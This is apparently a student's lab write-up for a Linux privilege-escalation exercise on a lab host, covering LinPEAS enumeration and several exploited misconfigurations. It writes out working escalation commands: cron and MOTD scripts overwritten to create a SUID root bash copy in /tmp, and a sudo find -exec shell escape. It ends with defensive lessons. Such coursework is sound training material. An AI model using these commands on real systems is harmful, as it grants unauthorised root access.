SEC-335 Linux Privilege Escalation Lab: Vulnerability, Discovery & Exploitation Guide

# SEC-335 Linux Privilege Escalation Lab: Vulnerability, Discovery & Exploitation Guide

## Objective

The objective of this lab was to enumerate a Linux target, identify potential privilege-escalation vulnerabilities, test the identified vectors, and document the results using terminal screenshots. The investigation covered LinPEAS, SUID binaries, sudo permissions, writable directories and scripts, scheduled root tasks, PATH configuration, and MOTD execution.

## Lab Environment

| Item             | Value           |
| ---------------- | --------------- |
| Target hostname  | `ws-01`         |
| Target IP        | `192.168.3.205` |
| SSH port         | `10001`         |
| Initial user     | `bthomas`       |
| Initial UID      | `1004`          |
| Enumeration tool | LinPEAS         |

# Phase 0: Preparation and Enumeration

### Initial Access and Sudo Permissions

<img width="1347" height="565" alt="Initial access, hostname, id, and sudo permissions" src="[https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9](https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9)" />

This screenshot shows the target hostname, current user identity, and `sudo -l` output.

### LinPEAS Full Output

[View the full LinPEAS output](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)

<img width="1185" height="872" alt="SUID binary enumeration" src="[https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36](https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36)" />

The SUID search was performed with:

```
find / -perm -4000 -type f 2>/dev/null
```

### Manual Enumeration

<img width="1281" height="885" alt="Manual enumeration of SUID files, writable directories, cron jobs, and PATH" src="[https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af](https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af)" />

The following commands examined SUID binaries, directory permissions, cron configurations, and the PATH environment variable:

```
find / -perm -4000 -type f 2>/dev/null
ls -ld /opt/lab/bin
ls -la /opt/lab/bin
ls -ld /opt/lab/scripts
ls -la /opt/lab/scripts
ls -ld /etc/update-motd.d
cat /etc/cron.d/lab-backup
cat /etc/cron.d/lab-rotate
cat /etc/cron.d/lab-agent
echo "$PATH"
```

<img width="1184" height="610" alt="Additional enumeration of PATH configuration, scripts, and tools" src="[https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527](https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527)" />

Additional checks examined the PATH configuration, executable permissions, script contents, and available tools:

```
cat /etc/profile.d/lab-path.sh
ls -l /opt/lab/bin/agent
ls -l /opt/lab/bin/python3
cat /opt/lab/bin/backup.sh
cat /opt/lab/scripts/rotate.sh
ls -la /opt/lab/tools
```

# Phase 1: Writable Directory and Root Cron Job

### Discovery

<img width="926" height="380" alt="Backup cron configuration and script permissions" src="[https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9](https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9)" />

The following commands inspected the backup cron job, directory permissions, and original script:

```
cat /etc/cron.d/lab-backup
ls -ld /opt/lab/bin
cat /opt/lab/bin/backup.sh
```

The script was scheduled to run as root, making its permissions important to the investigation.

### Script Modification

The following script was used during the test:

```
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V1] Backup cron payload executed"
EOF
chmod +x /opt/lab/bin/backup.sh
cat /opt/lab/bin/backup.sh
```

<img width="1649" height="677" alt="Backup script modification before waiting for cron execution" src="[https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7](https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7)" />

The shorter script-writing commands were also entered:

```
echo '#!/bin/bash' > /opt/lab/bin/backup.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/bin/backup.sh
```

### Verification

<img width="1596" height="828" alt="V1 verification showing network listeners, hostname, and root effective identity" src="[https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702](https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702)" />

After waiting for the scheduled task, the resulting shell was tested. The screenshot shows root effective privileges.

# Phase 2: Sudo NOPASSWD Wildcard Using find

<img width="1306" height="588" alt="Sudo find command and root identity verification" src="[https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b](https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b)" />

The following command tested the sudo rule involving `find`:

```
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
```

The `hostname` and `id` commands were then used to verify the target and resulting identity.

# Phase 3: World-Writable Cron Script

### Script Modification

<img width="1590" height="590" alt="V3 rotation script modification before waiting for cron execution" src="[https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa](https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa)" />

The rotation script was modified during the test:

```
echo '#!/bin/bash' > /opt/lab/scripts/rotate.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/scripts/rotate.sh
```

### Verification

<img width="1601" height="779" alt="V3 post-wait privilege-escalation verification" src="[https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce](https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce)" />

This screenshot documents the observed result after waiting for the scheduled task.

# Phase 4: Missing Agent Binary

### Initial Investigation

<img width="1607" height="511" alt="V4 missing agent binary investigation and preparation" src="[https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645](https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645)" />

Enumeration identified a root-scheduled task referencing `/opt/lab/bin/agent`, which was initially absent.

### Post-Wait Verification

<img width="1662" height="650" alt="V4 post-wait verification of the agent binary vector" src="[https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612](https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612)" />

This screenshot documents the observed result after the scheduled task had time to run.

# Phase 5: PATH Hijacking

<img width="1252" height="780" alt="V5 PATH hijacking investigation and testing" src="[https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b](https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b)" />

The investigation examined the PATH configuration, which placed `/opt/lab/bin` first. Privileged scripts that rely on PATH rather than absolute executable paths can be vulnerable if untrusted directories are searched.

The screenshot documents the test performed for this vector.

# Phase 6: World-Writable MOTD Directory

### Script Preparation

<img width="1524" height="543" alt="V6 MOTD payload preparation before disconnecting" src="[https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b](https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b)" />

The following script was prepared to test execution during a subsequent SSH login:

```
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V6] MOTD payload executed"
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
cat /etc/update-motd.d/99-lab-pwn
```

The SSH session was disconnected and re-established to test the login behavior.

### Login Verification

<img width="922" height="839" alt="V6 MOTD payload executed during SSH login" src="[https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30](https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30)" />

The login output contains the marker:

```
[V6] MOTD payload executed
```

<img width="971" height="437" alt="V6 root effective identity and target hostname verification" src="[https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd](https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd)" />

The verification output shows the hostname and `euid=0(root)`. The real UID remained `bthomas`, while the effective UID was root.

# Phase 7: SUID Python

<img width="1452" height="922" alt="V7 SUID Python one-line test" src="[https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7](https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7)" />

The SUID Python executable identified during enumeration was tested as a potential privilege-escalation vector. The one-liner shown in the screenshot attempted to change the process identity to root and launch a privileged shell.

The identity and hostname were checked with:

```
hostname
id
```

Successful execution of both identity changes should show `uid=0(root)` and `gid=0(root)`. The actual command output determines whether the test succeeded.

# Security Findings and Lessons Learned

The lab investigated several Linux configuration weaknesses:

1. **Writable directories:** Privileged tasks can become vulnerable when scripts or executables are stored in user-writable locations.

2. **Cron jobs:** Root-scheduled scripts must not be modifiable by unprivileged users.

3. **Sudo rules:** Wildcard permissions require careful review when the permitted command can execute other programs.

4. **Missing executables:** Privileged scheduled tasks should not reference executable paths that unprivileged users can create or replace.

5. **PATH configuration:** Privileged scripts should use trusted executable paths.

6. **MOTD scripts:** Login-time scripts must be protected from unauthorized modification.

7. **SUID binaries:** SUID executables, especially interpreters and programs that can launch subprocesses, require careful auditing.

# Conclusion

This lab combined automated enumeration with manual inspection to investigate potential Linux privilege-escalation paths. The tests covered cron jobs, sudo permissions, writable directories, PATH configuration, MOTD scripts, and a SUID Python executable.

The LinPEAS report and terminal screenshots document the investigation. Each vector should be reported according to the results actually shown by the evidence, distinguishing a potential vulnerability from a verified privilege escalation.

